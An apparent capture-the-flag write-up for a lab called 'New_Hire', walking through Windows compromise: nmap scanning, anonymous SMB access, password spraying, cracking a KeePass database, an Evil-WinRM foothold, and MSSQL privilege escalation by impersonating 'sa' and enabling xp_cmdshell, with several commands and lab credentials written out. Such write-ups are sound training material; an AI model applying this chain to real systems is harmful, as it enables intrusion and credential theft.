# 🟢 New\_Hire

### <mark style="color:red;">Challenge</mark>

<figure><img src="../../../.gitbook/assets/image (283).png" alt=""><figcaption></figcaption></figure>

***

***

### <mark style="color:$success;">network scanning and footprinting</mark>

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-19 10:21 -0500
Nmap scan report for 10.1.10.172
Host is up (0.24s latency).
Not shown: 995 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-19T15:22:49+00:00; +2s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Domain_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Computer_Name: WIN-0MTGMLVOBBO
|   DNS_Domain_Name: WIN-0MTGMLVOBBO
|   DNS_Computer_Name: WIN-0MTGMLVOBBO
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-19T15:22:11+00:00
| ssl-cert: Subject: commonName=WIN-0MTGMLVOBBO
| Not valid before: 2026-08-29T19:25:58
|_Not valid after:  2027-02-28T19:25:58
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Timing level 5 (Insane) used
No OS matches for host
Network Distance: 3 hops
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 2s, deviation: 0s, median: 1s
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2026-12-19T15:22:13
|_  start_date: N/A

TRACEROUTE (using port 139/tcp)
HOP RTT       ADDRESS
1   242.79 ms 10.200.0.1
2   ...
3   243.43 ms 10.1.10.172

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 82.48 seconds
```

***

### <mark style="color:$success;">Enumeration</mark>

#### <mark style="color:yellow;">1. SMB enumeration</mark>

as there is no credentials provided we will NULL and guest access

```
smbclient -N -L 10.1.10.172
```

<figure><img src="../../../.gitbook/assets/image (284).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (285).png" alt=""><figcaption></figcaption></figure>

Let's see what's in share

```
impacket-smbclient 'g':''@10.1.10.172 -no-pass
```

<figure><img src="../../../.gitbook/assets/image (286).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (287).png" alt=""><figcaption></figcaption></figure>

#### <mark style="color:yellow;">2. File Enumeration(Sensitive Data Exposure)</mark>

<figure><img src="../../../.gitbook/assets/image (288).png" alt=""><figcaption></figcaption></figure>

Got 2 user:

`fred.green` and `lynda.smith`

and 1 password:

`MegaCorp2026!`

<figure><img src="../../../.gitbook/assets/image (290).png" alt=""><figcaption></figcaption></figure>

so these are the new employees that are given temporary password

<figure><img src="../../../.gitbook/assets/image (291).png" alt=""><figcaption></figcaption></figure>

2 more names

#### <mark style="color:yellow;">3. Password Spraying</mark>

<figure><img src="../../../.gitbook/assets/image (293).png" alt=""><figcaption></figcaption></figure>

got `Tim.Torner` and `Jose.Castillo`

<figure><img src="../../../.gitbook/assets/image (294).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (296).png" alt=""><figcaption></figcaption></figure>

got IT share access with `Tim.Torner` but not with `Jose.Castillo`

#### <mark style="color:yellow;">4. Accessing Restricted Share</mark>

<figure><img src="../../../.gitbook/assets/image (297).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (298).png" alt=""><figcaption></figcaption></figure>

#### <mark style="color:yellow;">5. Trying to crack open the keepass Database</mark>

after some research about keepass database I came to conclusion that we need to extract hash and crack it

Kali Linux already has the `keepass2john` installed

```
keepass2john Database.kdb > hash.txt
```

<figure><img src="../../../.gitbook/assets/image (299).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (300).png" alt=""><figcaption></figcaption></figure>

got password for database `princess`

#### <mark style="color:yellow;">6. Accesing Keepass Database</mark>

I used `keepassxc` to access database:

<figure><img src="../../../.gitbook/assets/image (301).png" alt=""><figcaption></figcaption></figure>

but I ran into problem because it's old database so I proceeded with the instruction given in the Error

<figure><img src="../../../.gitbook/assets/image (302).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (303).png" alt=""><figcaption></figcaption></figure>

got some more credentials for now we will focus on Fred Green as that person was mentioned in the mail(Sender)

***

### <mark style="color:$success;">Getting Foothold</mark>

#### <mark style="color:yellow;">1. Evil-WinRm to Fred.Green</mark>

<figure><img src="../../../.gitbook/assets/image (304).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (305).png" alt=""><figcaption></figcaption></figure>

#### <mark style="color:yellow;">2. Enumerating Windows</mark>

<figure><img src="../../../.gitbook/assets/image (306).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (307).png" alt=""><figcaption></figcaption></figure>

we need to get to `sysadmin`

<figure><img src="../../../.gitbook/assets/image (308).png" alt=""><figcaption></figcaption></figure>

sql is running

```
Get-ChildItem -Path C:\ -Filter "sqlservr*" -Recurse -ErrorAction SilentlyContinue | Select-Object FullName, Length, LastWriteTime
```

<figure><img src="../../../.gitbook/assets/image (309).png" alt=""><figcaption></figcaption></figure>

#### <mark style="color:yellow;">3. Port Forwarding</mark>

<figure><img src="../../../.gitbook/assets/image (310).png" alt=""><figcaption></figcaption></figure>

#### <mark style="color:yellow;">4. MSSQL Exploitation</mark>

```
proxychains impacket-mssqlclient fred.green:'7ERRI9Q0YEfvJYF'@localhost -windows-auth
```

<figure><img src="../../../.gitbook/assets/image (311).png" alt=""><figcaption></figcaption></figure>

Checking for impersonation

```
SELECT grantee.name AS Grantee, target.name AS Can_Impersonate FROM sys.server_permissions perm JOIN sys.server_principals grantee ON perm.grantee_principal_id = grantee.principal_id JOIN sys.server_principals target ON perm.major_id = target.principal_id WHERE perm.permission_name = 'IMPERSONATE';
```

<figure><img src="../../../.gitbook/assets/image (312).png" alt=""><figcaption></figcaption></figure>

Exploiting impersonation:

```
EXECUTE AS LOGIN = 'sa'
```

<figure><img src="../../../.gitbook/assets/image (313).png" alt=""><figcaption></figcaption></figure>

Enabling `xp_cmdshell`:

```
EXEC sp_configure 'show advanced options', 1;
```

```
RECONFIGURE;
```

```
EXEC sp_configure 'xp_cmdshell', 1;
```

```
RECONFIGURE;
```

<figure><img src="../../../.gitbook/assets/image (314).png" alt=""><figcaption></figcaption></figure>

Now you can revershell or any other method to get to password to win this challenge

<figure><img src="../../../.gitbook/assets/image (315).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (316).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (317).png" alt=""><figcaption></figcaption></figure>
